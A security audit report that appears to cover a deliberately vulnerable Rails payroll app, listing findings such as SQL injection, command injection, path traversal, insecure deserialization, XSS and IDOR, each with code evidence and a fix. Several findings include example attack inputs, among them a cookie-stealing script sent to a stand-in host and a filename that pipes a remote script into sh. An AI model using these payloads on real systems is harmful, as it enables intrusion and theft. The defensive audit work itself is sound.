
## Dockerfile

### [MEDIUM] Container runs as root due to missing USER directive
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER`, so the Ruby application and every process it spawns (web server, workers, shells) execute as UID 0 (root) inside the container. If an attacker gains code execution through the application (e.g., a web exploit or a compromised gem pulled in by `bundle install`), they immediately hold root privileges in the container — making it far easier to modify the root filesystem, tamper with the app, mount/abuse host devices or sockets, and attempt container escape. Fix by creating and switching to an unprivileged user (e.g., `RUN useradd -m app && chown -R app /myapp` followed by `USER app`).

### [LOW] Base image referenced by mutable tag instead of immutable digest
- **File**: `Dockerfile:1`
- **CWE**: CWE-829
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
```
- **Explanation**: The base image is pinned only to the mutable tag `ruby:3.4.1`, not to a content digest. Tag references can be re-pointed, and pulls go through whatever registry/mirror is configured, so builds are not reproducible and a compromised registry, mirror, or CI cache can substitute a malicious image (software supply-chain attack) that will be silently used by `bundle install` and the final application. Pin the image by digest (e.g., `ruby:3.4.1@sha256:<digest>`) and verify it in CI.

### [LOW] Entire build context copied into image with ADD, risking secret leakage
- **File**: `Dockerfile:9`
- **CWE**: CWE-200
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD .` blindly copies the whole build context into the image. Unless a strict `.dockerignore` is enforced, sensitive files commonly present in a project directory (`.env`, `.git/` history, database credentials, API keys, TLS keys) are baked into the image layers and persist in every registry the image is pushed to, where anyone with pull access can extract them. Additionally, `ADD` carries extra semantics (automatic tar extraction, remote URL fetching) that can behave unexpectedly; `COPY` with explicit paths is the safer choice. Use a minimal `.dockerignore` and `COPY` only the files the image needs.

## app/controllers/admin_controller.rb

### [CRITICAL] Authorization bypass — admin check skipped when attacker sets `admin_id=1`
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-863
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The only authorization guard for every admin action (`dashboard`, `analytics`, `get_all_users`, `update_user`, `delete_user`) is applied conditionally on an attacker-controlled request parameter. When a request includes `admin_id=1`, `admin_param` evaluates to `false` and the `administrative` check (which verifies `current_user.admin?`) is never invoked. Any authenticated non-admin (and potentially unauthenticated user, if no global auth filter exists) can simply append `?admin_id=1` to any admin URL — e.g. `GET /admin/get_all_users?admin_id=1` — and gain full access to admin functionality: enumerate all users, view analytics, delete users, and modify user records (see the mass-assignment finding below, which chains this into complete admin account takeover). The authorization decision must never depend on a client-supplied parameter.

### [HIGH] Mass assignment in `update_user` permits privilege escalation and account takeover
- **File**: `app/controllers/admin_controller.rb:45`
- **CWE**: CWE-915
- **Evidence**:
```
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The controller explicitly bypasses strong parameters (`to_unsafe_h`) and passes the raw `params[:user]` hash straight into `user.update`, so every attribute on the `User` model is writable from the request — including `admin`, `email`, `password`, and `password_confirmation`. Chained with the `admin_id=1` authorization bypass above, any authenticated user can send `PATCH /admin/update_user?admin_id=1` with `user[password]=attackerpass&user[password_confirmation]=attackerpass` to reset the admin account's password and log in as the administrator, or set `user[admin]=true` / overwrite any user's email to hijack accounts. Even for legitimate admins, there is no whitelist of updatable attributes, so form tampering grants arbitrary attribute modification on any user ID.

### [HIGH] SQL injection — attacker-controlled `field` keys passed as the query field list
- **File**: `app/controllers/admin_controller.rb:17`
- **CWE**: CWE-89
- **Evidence**:
```
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The `fields` value is built by joining the raw keys of the `params[:field]` hash, which are fully attacker-controlled strings, and handed to the model layer as the column/field list for the query. A request such as `?ip=127.0.0.1&field[* FROM users;--]=x` yields `fields = "* FROM users;--"`. In the standard implementation of such a helper (`select(fields)` inside `Analytics.hits_by_ip`), this string is interpolated directly into the `SELECT` clause, allowing an attacker to inject arbitrary SQL (UNION-based extraction of the `users` table, error-based enumeration, stacked statements depending on the adapter). Field lists passed to the query layer must be whitelisted server-side, never taken from request keys.

### [MEDIUM] `get_user` excluded from authorization — IDOR exposing arbitrary user data
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-862
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
```
- **Explanation**: `except: [:get_user]` removes this action from the authorization filter entirely, so no admin check is ever performed for it, regardless of who is calling. Any user (or anonymous visitor, if no application-wide authentication filter applies) can request `/admin/get_user?admin_id=<n>` with sequential IDs and retrieve the rendered record for any user — the admin edit view exposes PII such as email, name, and the admin flag. This is a broken-access-control/IDOR issue enabling enumeration and disclosure of all user accounts' data; the action must require an authorized admin like the rest of the controller.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unsafe reflection via attacker-controlled `constantize` leading to full database dump
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-470
- **Evidence**:
```
    def show
      if params[:class]
        model = params[:class].classify.constantize
        respond_with model.find(params[:id]).to_json
      end
    end

    def index
      if params[:class]
        model = params[:class].classify.constantize
        respond_with model.all.to_json
```
- **Explanation**: The class name is taken directly from user input and resolved with `constantize`, letting the attacker select any model in the application. Because authentication is skipped (see below) and the result is serialized with `to_json` (which by default dumps every column), a single unauthenticated request such as `GET /api/v1/mobile/index?class=user` returns the entire `users` table — including sensitive columns like email, `password_digest`, and API tokens. Any other model (e.g. `?class=api_key`, `?class=invoice`) can be dumped the same way, and resolving arbitrary constants can also instantiate unintended application classes. Even with authentication restored, this would still let any authenticated user mass-dump records of models they should not access (broken access control / mass data exposure).

### [HIGH] Authentication disabled for the whole controller
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```
  skip_before_action :authenticated
```
- **Explanation**: `skip_before_action :authenticated` removes the global authentication filter from every action in this controller, making `show` and `index` fully public. Combined with the `constantize` flaw above, this gives unauthenticated attackers direct read access to arbitrary database tables. Even absent that flaw, any future action added to this controller is silently unauthenticated, and the only remaining "gate" is the spoofable mobile user-agent check.

### [LOW] Ineffective user-agent access gate (spoofable and non-halting)
- **File**: `app/controllers/api/v1/mobile_controller.rb:26`
- **CWE**: CWE-290
- **Evidence**:
```
  def mobile_request?
    if session[:mobile_param]
      session[:mobile_param] == "1"
    else
      request.user_agent =~ /ios|android/i
    end
  end
```
- **Explanation**: If this check is intended to restrict the endpoint to mobile clients, it fails on two levels: (1) a `before_action` that merely returns a boolean does not halt the Rails callback chain (only `render`/`redirect_to`/`head` do), so requests are never actually blocked; (2) the `User-Agent` header is fully attacker-controlled, so any client can send `User-Agent: ios` (or set `session[:mobile_param] = "1"`) to pass the check. Any access decision must not rely on user-agent spoofing.

## app/controllers/application_controller.rb



## app/controllers/benefit_forms_controller.rb

### [HIGH] Arbitrary file read via path traversal in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```
   11       path = params[:name]
   12       file = params[:type].constantize.new(path)
   13       send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is passed unvalidated straight into `send_file`, which serves any path on the filesystem — Rails does not restrict `send_file` to a base directory. An attacker can request an absolute path (`GET /benefit_forms/download?name=/etc/passwd&type=File`) or traverse out of the data directory (`?name=../../config/master.key`). This allows reading sensitive files such as `config/credentials.yml.enc`, `config/master.key`, `.env`, database configuration, application source, and private keys, typically leading to full application compromise.

### [HIGH] Unsafe constantization of user-controlled input
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```
   12       file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is used to look up and instantiate an arbitrary class with an attacker-controlled constructor argument. For example, `type=File&name=/etc/shadow` yields `File.new("/etc/shadow")`, which `send_file` happily streams (File objects respond to `to_path`), turning the endpoint into a filesystem-read primitive independent of the intended `Benefits` model. Depending on which classes are loaded, `constantize` + `.new` can also reach classes with side effects in `initialize`, providing a path to code execution. Class names should never come from request parameters; use an explicit allowlist mapping (e.g., `{ "pdf" => "Benefits" }`).

### [MEDIUM] Missing authorization — any user can list and download all uploaded files
- **File**: `app/controllers/benefit_forms_controller.rb:9-16` (and `69-78`)
- **CWE**: CWE-862
- **Evidence**:
```
    9    def download
   10     begin
   11       path = params[:name]
   12       file = params[:type].constantize.new(path)
   13       send_file file, disposition: "attachment"
...
   71      @uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
```
- **Explanation**: There is no ownership or role check anywhere in the controller. `index`/`load_uploaded_files` lists every file in the shared data directory to any user, and `download` serves any file by name without verifying it belongs to `current_user`. Any authenticated user can enumerate and retrieve other users' benefit forms (payroll/ID/medical documents), an IDOR/broken access control issue.

### [MEDIUM] Sensitive uploads stored in the public web root, served without authentication
- **File**: `app/controllers/benefit_forms_controller.rb:70`
- **CWE**: CWE-219
- **Evidence**:
```
   70      data_path = Rails.root.join("public", "data")
```
- **Explanation**: The controller lists uploads from `public/data`, i.e., the application's static file directory. Files placed there are served directly by the web server/Rails static middleware, completely bypassing any Rails authentication or authorization. Benefit form documents (PDFs, ID scans, etc.) are therefore retrievable by unauthenticated users who know or guess the URL (original filenames are even echoed back in the upload flash message at line 59, aiding guessing/enumeration). Uploads should be stored outside `public/` and served through an authenticated controller action.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-controlled object via `Marshal.load` (RCE)
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `reset_password` action (which is unauthenticated due to `skip_before_action :authenticated`) deserializes an attacker-supplied Base64 payload with `Marshal.load`. Ruby's `Marshal` format was never designed for untrusted input: a crafted serialized object graph triggers well-known gadget chains (e.g., `ERB`/`Kernel#system`-based payloads) that execute arbitrary operating-system commands on the server during deserialization — full remote code execution with no authentication required. Additionally, the deserialized object is used directly as the record to update (`user.password = ...; user.save!`), so an attacker can also forge a `User` object for any id and overwrite any account's password, completely bypassing the token check performed in `confirm_token`.

### [CRITICAL] Predictable password reset token (MD5 of email + sequential ID)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-330
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is not random at all — it is the user's (sequential, enumerable) database id concatenated with the unsalted MD5 hash of the user's email address. Both values are known or guessable by an attacker: user ids are typically small integers, and email addresses are public or easily obtained. An attacker computes `"<id>-#{MD5(email)}"` offline, submits it to `confirm_token`, passes `is_valid?` (line 60 compares exactly this MD5), and reaches the new-password step for any victim — full account takeover without access to the victim's inbox. The token also never expires, so a leaked/derived token remains valid indefinitely. Tokens must be generated with a CSPRNG (e.g., `SecureRandom.hex(32)`), stored hashed server-side, single-use, and time-limited.

### [HIGH] Reflected XSS via `html_safe` on user-supplied email parameter
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The raw `params[:email]` value is interpolated into the flash message and then explicitly marked `html_safe`, which suppresses Rails' output escaping when the flash is rendered in the layout. An attacker crafts a URL such as `/forgot_password?email=<script>document.location='https://evil.example/?c='+document.cookie</script>` and sends it to a victim; the injected JavaScript executes in the victim's authenticated session context, enabling session hijacking, credential theft, or defacement. Remove `.html_safe` so the value is HTML-escaped on render.

### [LOW] User account enumeration through differential flash messages
- **File**: `app/controllers/password_resets_controller.rb:32-36`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  ...
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The response differs depending on whether the submitted email address exists in the database (success message vs. error message), allowing an unauthenticated attacker to enumerate registered users by submitting candidate emails and observing the flash message. This aids follow-on attacks such as the predictable-token abuse above or targeted phishing. Respond with a generic message regardless of whether the account exists.

## app/controllers/pay_controller.rb

### [HIGH] Broken access control (IDOR) in `destroy` — any user can delete other users' payment records
- **File**: `app/controllers/pay_controller.rb:29-30`
- **CWE**: CWE-639
- **Evidence**:
```ruby
pay = Pay.find_by_id(params[:id])
if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up solely by the attacker-supplied `params[:id]` with no ownership check (e.g., `pay.user_id == current_user.id`). Any authenticated user can enumerate or iterate IDs and delete other users' direct-deposit (`Pay`) records, causing loss of payroll data and potential payroll redirection disruption. The record should be scoped to the current user (e.g., `current_user.pay.find_by_id(params[:id])`) or the ownership verified before destroy.

### [HIGH] Decryption oracle: endpoint decrypts arbitrary attacker-supplied ciphertext with no authorization
- **File**: `app/controllers/pay_controller.rb:38-42`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: This action takes any value from `params[:value_to_decrypt]`, decrypts it with the application-wide `Encryption` key, and returns the plaintext — without verifying that the ciphertext belongs to `current_user` and without any authorization/audit. Since encryption of sensitive data at rest is typically done with a single global key, any authenticated user who obtains a ciphertext belonging to another user (from a database dump, backup, log file, error message, or an API response that returns the stored encrypted value, e.g., via `current_user.pay.as_json` in `show`) can submit it here and recover the plaintext bank account number. This effectively defeats the encryption-at-rest control and turns the endpoint into a decryption oracle for all sensitive values in the system. The action must verify the caller owns the record containing the ciphertext (and ideally should not exist at all — decryption should happen server-side only where needed).

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via attacker-controlled `url` parameter after login
- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` request parameter is used verbatim as the redirect target after successful authentication. An attacker sends a victim a link such as `https://<legit-app>/login?url=https://evil.example/` (the value is preserved through the login form via `@url` set in `new`). After the victim enters valid credentials, `redirect_to path` sends them to the attacker-controlled site, which can host a convincing phishing page (e.g., "session expired, log in again") to harvest credentials, or deliver a malicious payload. There is no validation that `params[:url]` is a same-origin relative path (e.g., checking it starts with `/` and not `//`), so absolute external URLs are fully permitted.

### [LOW] Remember-me auth token cookie stored without HttpOnly/Secure flags
- **File**: `app/controllers/sessions_controller.rb:22`
- **CWE**: CWE-1004
- **Evidence**:
```
if params[:remember_me]
  cookies.permanent[:auth_token] = user.auth_token
```
- **Explanation**: The long-lived authentication bearer token is written with `cookies.permanent` (≈20-year expiry) without `httponly: true` or `secure: true`. Unlike the session cookie, this cookie is readable by client-side JavaScript, so any XSS vulnerability in the application lets an attacker exfiltrate a token that grants permanent account access; without the `Secure` flag the token is also transmitted in cleartext over HTTP, enabling interception via network MITM. Because the same static `auth_token` value is reused indefinitely, a once-stolen token never expires. Fix: `cookies.permanent[:auth_token] = { value: user.auth_token, httponly: true, secure: true }` and rotate the token on use/password change.

### [LOW] No brute-force protection on the login endpoint
- **File**: `app/controllers/sessions_controller.rb:11`
- **CWE**: CWE-307
- **Evidence**:
```
def create
  path = params[:url].present? ? params[:url] : home_dashboard_index_path
  begin
    # Normalize the email address, why not
    user = User.authenticate(params[:email].to_s.strip.downcase, params[:password])
```
- **Explanation**: The `create` action verifies passwords with no rate limiting, account lockout, or delay/captcha mechanism (the only skipped filters are `has_info` and `authenticated`; nothing throttles failed attempts). An attacker can enumerate and brute-force passwords for arbitrary accounts by repeatedly POSTing to this endpoint, since every failed attempt simply re-renders the form with a flash error. This makes weak/reused passwords trivially crackable and enables large-scale credential stuffing.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via catastrophic regex backtracking in username validation
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```
def redos_username
  username = params[:username]

  # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
  # This is the canonical ReDoS example
  username_pattern = /^(a+)+$/

  begin
    start_time = Time.now
    is_valid = username =~ username_pattern
```
- **Explanation**: The pattern `(a+)+` is the canonical catastrophic-backtracking regex, and it is applied directly to attacker-controlled, unauthenticated input (authentication is skipped for this controller). A single request such as `?username=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!` (long run of `a` followed by a non-matching character) forces the regex engine to explore exponentially many ways to split the run between the nested quantifiers, pinning a worker thread and burning CPU. The `rescue Regexp::TimeoutError` does not prevent the CPU burn — it only caps it at the global `Regexp.timeout` (1s by default in Rails 8); if that setting is absent (plain Ruby < 3.2 / not configured), the request hangs indefinitely. Since the endpoint is unauthenticated, an attacker can send a small number of concurrent requests with ~40-byte payloads to exhaust the CPU/thread pool and deny service to all users. The returned `time_elapsed` value even acts as a timing oracle for tuning the payload.

### [MEDIUM] ReDoS via complex email regex with nested quantifiers on unauthenticated input
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```
def redos_email
  email = params[:email]

  # VULNERABLE: Complex email regex with nested quantifiers
  # This pattern is susceptible to catastrophic backtracking
  email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/

  begin
    start_time = Time.now
    is_valid = email =~ email_pattern
```
- **Explanation**: A complex email-validation regex containing nested quantifiers (`([a-zA-Z0-9\-]+\.)+` combined with further quantified groups and alternations) is executed against `params[:email]` with no length limit and no authentication. Crafted inputs force the engine into heavy backtracking; each malicious request consumes CPU up to the regex timeout (1s under the Rails 8 default, unbounded if `Regexp.timeout` is not configured, in which case the worker thread hangs forever). Because the endpoint is unauthenticated and no rate limiting is applied, an attacker can issue many parallel requests to exhaust server CPU and cause denial of service. A safe variant (`redos_email_safe`) exists in the same controller, but the vulnerable endpoint remains routed and reachable.

### [MEDIUM] Authentication filter skipped for entire controller, exposing dangerous endpoints unauthenticated
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-306
- **Evidence**:
```
class TutorialsController < ApplicationController
  skip_before_action :has_info
  skip_before_action :authenticated
```
- **Explanation**: `skip_before_action :authenticated` disables the authentication before_action for every action in `TutorialsController`, so all endpoints — including the CPU-intensive ReDoS endpoints (`redos_email`, `redos_username`) and diagnostic endpoints (`check_dependencies`) — are reachable without any credentials. There is no compensating authorization or rate limiting anywhere in the controller. This breaks access control (CWE-306) and is the enabler that turns the regex flaws above into a trivially exploitable, unauthenticated denial-of-service: any anonymous user can repeatedly invoke the regex-matching endpoints to consume server CPU. It also exposes internal information (validation timing data, dependency-scanning details) to unauthenticated users.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `user[id]` request parameter is interpolated directly into the SQL predicate. An attacker can submit `user[id]` = `' OR email='admin@example.com' --` (or `' OR 1=1 --`) to make the query match an arbitrary row, e.g. the admin account. Since the code then updates that record (lines 32–35), the attacker can change the victim's password and take over the account. Depending on the database backend, stacked queries or UNION-based payloads also allow reading or modifying arbitrary table data.

### [CRITICAL] Broken access control (IDOR) — any user can update any other account
- **File**: `app/controllers/users_controller.rb:29-34`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The `update` action never verifies that `params[:user][:id]` belongs to `current_user`. Any authenticated user can supply another user's ID and change that user's email, name, and password (no current-password check at line 33). This enables horizontal privilege escalation and full account takeover of any user, including administrators, by simply forging the `user[id]` parameter in a POST to the update endpoint.

### [HIGH] Mass assignment — `admin` attribute permitted on update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The strong-parameters whitelist includes the `admin` flag. A normal authenticated user can send `user[admin]=true` in the update request and escalate their own account to administrator, gaining full control of the application. (The comment on line 53 is misleading — the attribute is explicitly permitted, so it is honored in every environment.)

### [HIGH] Mass assignment — `permit!` on registration allows setting arbitrary model attributes
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit!
```
- **Explanation**: `permit!` whitelists every parameter, so the public, unauthenticated `create` action (see `skip_before_action :authenticated, only: [:new, :create]` on line 4) passes all attacker-controlled attributes straight to `User.new`. An attacker can register with `user[admin]=true` to create an administrator account outright, or tamper with other sensitive attributes (e.g., `password_digest`, email-verification/bypass flags) depending on the `User` model, achieving unauthenticated privilege escalation.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference (IDOR) — unauthorized access to other users' work info
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller loads a user record based solely on the client-supplied `user_id` parameter and never verifies that it matches the currently authenticated user (`current_user`). The only restriction enforced is that the target record must not belong to an admin. An authenticated attacker can therefore iterate over `user_id` values (e.g., `GET /work_info?user_id=2`, `?user_id=3`, …) and retrieve the work information (e.g., salary, SSN, employee data) of any other non-admin user, resulting in a mass disclosure of sensitive personal data. The error message even leaks that a given ID belongs to an admin (different flash/redirect behavior vs. a valid non-admin ID), aiding enumeration. Fix: derive the record from the session (e.g., `current_user`) or enforce an explicit authorization check that `params[:user_id]` belongs to the requesting user before rendering.

## app/models/benefits.rb

### [CRITICAL] OS Command Injection via uploaded filename
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `system` with a single string argument spawns a shell (`/bin/sh -c`), and `file.original_filename` is fully attacker-controlled (it comes straight from the multipart `Content-Disposition` header of the upload request). A crafted filename such as `x; curl http://evil.sh/p.sh | sh; #` or `` x`reboot` `` is interpolated into the command string, so the shell executes the attacker's commands as the Rails/web user. This grants direct remote code execution and full server compromise. The command must be invoked with an array form (`system("cp", full_file_name, dest)`) or `FileUtils.cp` after sanitizing the filename.

### [CRITICAL] Path Traversal — arbitrary file write from `original_filename`
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: The upload destination is built by concatenating the raw, attacker-controlled `file.original_filename` into the path with no use of `File.basename`, sanitization, or allowlist. A filename containing `../` sequences (e.g. `../../config/initializers/evil.rb`, `../../../home/app/.ssh/authorized_keys`, or `../../../../etc/cron.d/pwn`) escapes `public/data` and lets the attacker write arbitrary content to any path writable by the application user. Because both the path and the file body are attacker-controlled, this leads to remote code execution (overwriting Rails initializers/app code, planting cron jobs, adding SSH keys) or destruction of arbitrary files. Generate a server-side random filename (or at minimum apply `File.basename`) and validate the resolved path stays inside the intended directory.

### [HIGH] Unrestricted file upload into the web root (stored XSS / unauthenticated exposure)
- **File**: `app/models/benefits.rb:5-8`
- **CWE**: CWE-434
- **Evidence**:
```
data_path = Rails.root.join("public", "data")
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: Uploaded files are written directly under `public/`, where they are served statically by Rails/the web server with no authentication or authorization check, and both the file content and the extension are attacker-controlled. An attacker can upload an `.html` or `.svg` file containing JavaScript; any user who visits `/data/<name>.html` (or is tricked into doing so) executes that script in the application's origin, resulting in stored XSS and session hijacking. There is also no restriction on file type/size, so arbitrary content (e.g., malware or phishing pages) can be hosted from the application's own domain. Store uploads outside `public/` and serve them through a controller that enforces auth and a `Content-Disposition: attachment` header with a safe `Content-Type`.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:45,55`
- **CWE**: CWE-916
- **Evidence**:
```
    if user.password == Digest::MD5.hexdigest(password)
```
```
  def hash_password
    if will_save_change_to_password?
      self.password = Digest::MD5.hexdigest(self.password)
    end
  end
```
- **Explanation**: User passwords are stored as unsalted MD5 digests (`Digest::MD5.hexdigest`) both on save (`hash_password`) and during authentication. MD5 is a fast, broken hash with no per-user salt, so an attacker who obtains the password column (via SQL injection, backup leak, etc.) can recover passwords almost instantly using precomputed rainbow tables or GPU brute-forcing (billions of guesses/second), compromising every account including privileged ones. Passwords must be hashed with a memory-hard, salted KDF such as bcrypt, Argon2, or PBKDF2 (e.g., `has_secure_password` / `BCrypt::Password.create`).

### [LOW] User enumeration via distinct authentication error messages
- **File**: `app/models/user.rb:44,48`
- **CWE**: CWE-204
- **Evidence**:
```
      user = find_by_email(email)
      raise "#{email} doesn't exist!" if !(user)
      if user.password == Digest::MD5.hexdigest(password)
        auth = user
      else
        raise "Incorrect Password!"
      end
```
- **Explanation**: The `authenticate` method raises distinguishable errors depending on whether the account exists ("`<email>` doesn't exist!") versus whether the password is wrong ("Incorrect Password!"). An attacker can script login attempts against a list of emails and use the differing responses to enumerate valid user accounts, which can then be targeted for password spraying, phishing, or credential stuffing. The same error should be returned for both cases, and response timing should be normalized.

### [LOW] Weak password policy (6-character minimum, no complexity)
- **File**: `app/models/user.rb:5-9`
- **CWE**: CWE-521
- **Evidence**:
```
  validates :password, presence: true,
                       confirmation: true,
                       length: {within: 6..40},
                       on: :create,
                       if: :password
```
- **Explanation**: The only password strength control is a minimum length of 6 characters, with no complexity or breached-password checks. Combined with the unsalted-MD5 storage above, short passwords fall to dictionary/rainbow-table attacks in seconds, making offline cracking of any leaked hash trivial. Enforce a stronger minimum length (e.g., 12+) and check against known-compromised password lists.

## app/models/work_info.rb

### [HIGH] Cleartext storage of SSN — encryption callback disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The only code that encrypts the SSN and clears the plaintext attribute (`self.encrypted_ssn = ...; self.SSN = nil` in `encrypt_ssn`, lines 12–19) is wired exclusively via this `before_save` callback, which is commented out. As a result, every `WorkInfo` record persists the full SSN in plaintext in the `work_infos` table while `encrypted_ssn` remains empty. Any read access to the database — a SQL injection elsewhere in the app, a leaked dump/backup, a misconfigured replica, or a compromised DB account — exposes every employee's SSN directly, with no encryption layer to fall back on. This defeats the entire purpose of the `encrypt_ssn`/`decrypt_ssn` machinery and creates a mass PII-disclosure and compliance (e.g., GDPR/PCI-style) failure.

### [MEDIUM] Unauthenticated AES-CBC encryption of sensitive data (malleable ciphertext, static IV)
- **File**: `app/models/work_info.rb:12-19`
- **CWE**: CWE-327
- **Evidence**:
```
def encrypt_ssn
  aes = OpenSSL::Cipher.new(cipher_type)
  aes.encrypt
  aes.key = key[0..31]
  aes.iv = iv if iv != nil
  self.encrypted_ssn = aes.update(self.SSN) + aes.final
  self.SSN = nil
end
```
- **Explanation**: The data is encrypted with `aes-256-cbc` (line 39–41) and no integrity protection — no HMAC and no AEAD mode such as AES-GCM. CBC ciphertext is malleable: an attacker who can modify `encrypted_ssn` (e.g., via SQL injection or a writable data path) can flip bits to predictably alter decrypted plaintext bytes. Additionally, the IV is a static per-user value stored in `key_management` (line 34–37) and reused for every encryption, making encryption deterministic: identical SSNs under the same key/IV produce identical ciphertext, enabling plaintext-equality inference across records and updates. If any endpoint surfaces the `OpenSSL::Cipher::CipherError` raised on bad padding differently from a successful decrypt (e.g., via `last_four`), the service becomes a padding oracle allowing offline decryption of all stored ciphertexts.

### [MEDIUM] Single static encryption key shared by all records via global constant
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The encryption key is a single global constant `KEY` (truncated to 32 bytes at lines 15 and 24, `aes.key = key[0..31]`) used for every user's SSN, with no per-record or per-user key derivation, no key rotation, and no KMS/secret-manager integration. A constant in a Rails codebase is defined in source or committed configuration, so the key is effectively hard-coded: anyone with repository, CI, or config read access (a leaked repo, exposed `.env`, CI logs) obtains the key that decrypts every SSN in the database at once. Compromise of this one secret is a single point of total failure for all encrypted data.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled `first_name`
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```erb
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
